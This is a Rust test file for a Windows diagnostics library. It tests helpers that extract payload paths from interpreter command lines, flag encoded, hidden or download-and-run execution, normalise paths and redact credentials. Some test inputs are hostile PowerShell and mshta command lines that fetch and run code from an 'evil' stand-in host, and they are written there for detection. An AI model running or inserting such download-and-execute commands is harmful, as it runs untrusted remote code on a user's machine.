use syspulse_diagnostics::paths::{
    detect_inline_execution, extract_command_payloads, extract_executable_path,
    extract_persistence_targets, is_windows_absolute, normalize_windows_path, path_key,
    resolve_real_path_sync,
};
use syspulse_diagnostics::redact::redact_command;

#[test]
fn payloads_extract_scripts_and_dlls_from_interpreters() {
    assert_eq!(
        extract_command_payloads(Some(
            r#"powershell.exe -File "C:\A\b.ps1" -WindowStyle Hidden"#
        )),
        vec![r"C:\A\b.ps1".to_string()]
    );
    assert_eq!(
        extract_command_payloads(Some(r#"cmd.exe /c "C:\A\b.bat""#)),
        vec![r"C:\A\b.bat".to_string()]
    );
    assert_eq!(
        extract_command_payloads(Some(r"wscript.exe //B C:\A\x.vbs")),
        vec![r"C:\A\x.vbs".to_string()]
    );
    assert_eq!(
        extract_command_payloads(Some(r"rundll32.exe C:\A\x.dll,Entry")),
        vec![r"C:\A\x.dll".to_string()]
    );
    assert_eq!(
        extract_command_payloads(Some(r#"regsvr32.exe /s /u "C:\A\x.dll""#)),
        vec![r"C:\A\x.dll".to_string()]
    );
}

#[test]
fn payloads_ignore_non_interpreters_urls_switches_and_duplicates() {
    assert!(extract_command_payloads(Some(r"notepad.exe C:\A\x.ps1")).is_empty());
    assert!(extract_command_payloads(Some("mshta.exe http://evil/x.hta")).is_empty());
    assert!(extract_command_payloads(None).is_empty());

    let targets =
        extract_persistence_targets(Some(r"powershell.exe -File C:\A\b.ps1 -File c:\a\B.PS1"));
    assert_eq!(targets.executable.as_deref(), Some("powershell.exe"));
    assert_eq!(targets.payloads.len(), 1);
}

#[test]
fn inline_execution_flags_match_v1() {
    assert!(
        detect_inline_execution(Some("powershell.exe -EncodedCommand SQBFAFgA")).encoded_command
    );

    let download = detect_inline_execution(Some(
        r#"powershell -Command "IEX (New-Object Net.WebClient).DownloadString('http://evil/x.ps1')""#,
    ));
    assert!(download.download);
    assert_eq!(download.url.as_deref(), Some("http://evil/x.ps1"));

    let hidden = detect_inline_execution(Some("powershell.exe -WindowStyle Hidden"));
    assert!(!hidden.encoded_command);
    assert!(!hidden.download);
    assert!(hidden.hidden);
    assert_eq!(hidden.url, None);

    let hidden_short = detect_inline_execution(Some("cmd /c powershell -w hidden"));
    assert!(hidden_short.hidden);

    let empty = detect_inline_execution(None);
    assert!(!empty.encoded_command && !empty.download && !empty.hidden && empty.url.is_none());
}

#[test]
fn paths_normalize_and_key_windows_paths() {
    assert_eq!(
        normalize_windows_path("C:/Windows//System32/../cmd.exe"),
        r"C:\Windows\cmd.exe"
    );
    assert_eq!(normalize_windows_path(r"\\?\C:\A\B\..\C"), r"C:\A\C");
    assert_eq!(normalize_windows_path(r#""C:\A\b.exe""#), r"C:\A\b.exe");
    assert_eq!(normalize_windows_path(r"C:\A\"), r"C:\A\");
    assert_eq!(
        normalize_windows_path(r"\\server\share\a\..\b"),
        r"\\server\share\b"
    );
    assert_eq!(normalize_windows_path(""), ".");
    assert_eq!(path_key(r"C:\A\B.exe"), r"c:\a\b.exe");
    assert!(is_windows_absolute(r"C:\A"));
    assert!(is_windows_absolute(r"\\server\share"));
    assert!(!is_windows_absolute(r"C:A"));
    assert!(!is_windows_absolute("relative"));

    let existing = std::env::current_exe().expect("ejecutable de test");
    let existing_text = existing.to_string_lossy().into_owned();
    let resolved = resolve_real_path_sync(&existing_text);
    assert!(!resolved.is_empty());
    assert!(!resolved.starts_with(r"\\?\"));

    let fallback = resolve_real_path_sync(r"C:\ruta\que\no\existe\syspulse.exe");
    assert_eq!(fallback, r"C:\ruta\que\no\existe\syspulse.exe");
}

#[test]
fn paths_extract_executables_from_commands() {
    assert_eq!(
        extract_executable_path(Some(r#""C:\Program Files\App\app.exe" --flag"#)).as_deref(),
        Some(r"C:\Program Files\App\app.exe")
    );
    assert_eq!(
        extract_executable_path(Some(r"C:\Windows\System32\cmd.exe /c echo hola")).as_deref(),
        Some(r"C:\Windows\System32\cmd.exe")
    );
    assert_eq!(
        extract_executable_path(Some("notepad.exe file.txt")).as_deref(),
        Some("notepad.exe")
    );
    assert!(extract_executable_path(None).is_none());
    assert_eq!(extract_executable_path(Some("   ")), None);
    assert_eq!(extract_executable_path(Some(r#""""#)), None);
}

#[test]
fn redact_hides_credentials_without_touching_the_rest() {
    assert_eq!(redact_command(None), None);
    assert_eq!(redact_command(Some("")).as_deref(), Some(""));
    assert_eq!(
        redact_command(Some("chrome.exe --type=renderer --token=abc123")).as_deref(),
        Some("chrome.exe --type=renderer --token=[REDACTED]")
    );
    assert_eq!(
        redact_command(Some(r#"app.exe PASSWORD = "secreta" --ok"#)).as_deref(),
        Some("app.exe PASSWORD = [REDACTED] --ok")
    );
    assert_eq!(
        redact_command(Some("tool --api-key:xyz --apiKey=123 --passwd=abc")).as_deref(),
        Some("tool --api-key:[REDACTED] --apiKey=[REDACTED] --passwd=[REDACTED]")
    );
    assert_eq!(
        redact_command(Some("aws --secret=valor --pwd=otra")).as_deref(),
        Some("aws --secret=[REDACTED] --pwd=[REDACTED]")
    );
    assert_eq!(
        redact_command(Some("notepad.exe C:\\a.txt")).as_deref(),
        Some("notepad.exe C:\\a.txt")
    );
}
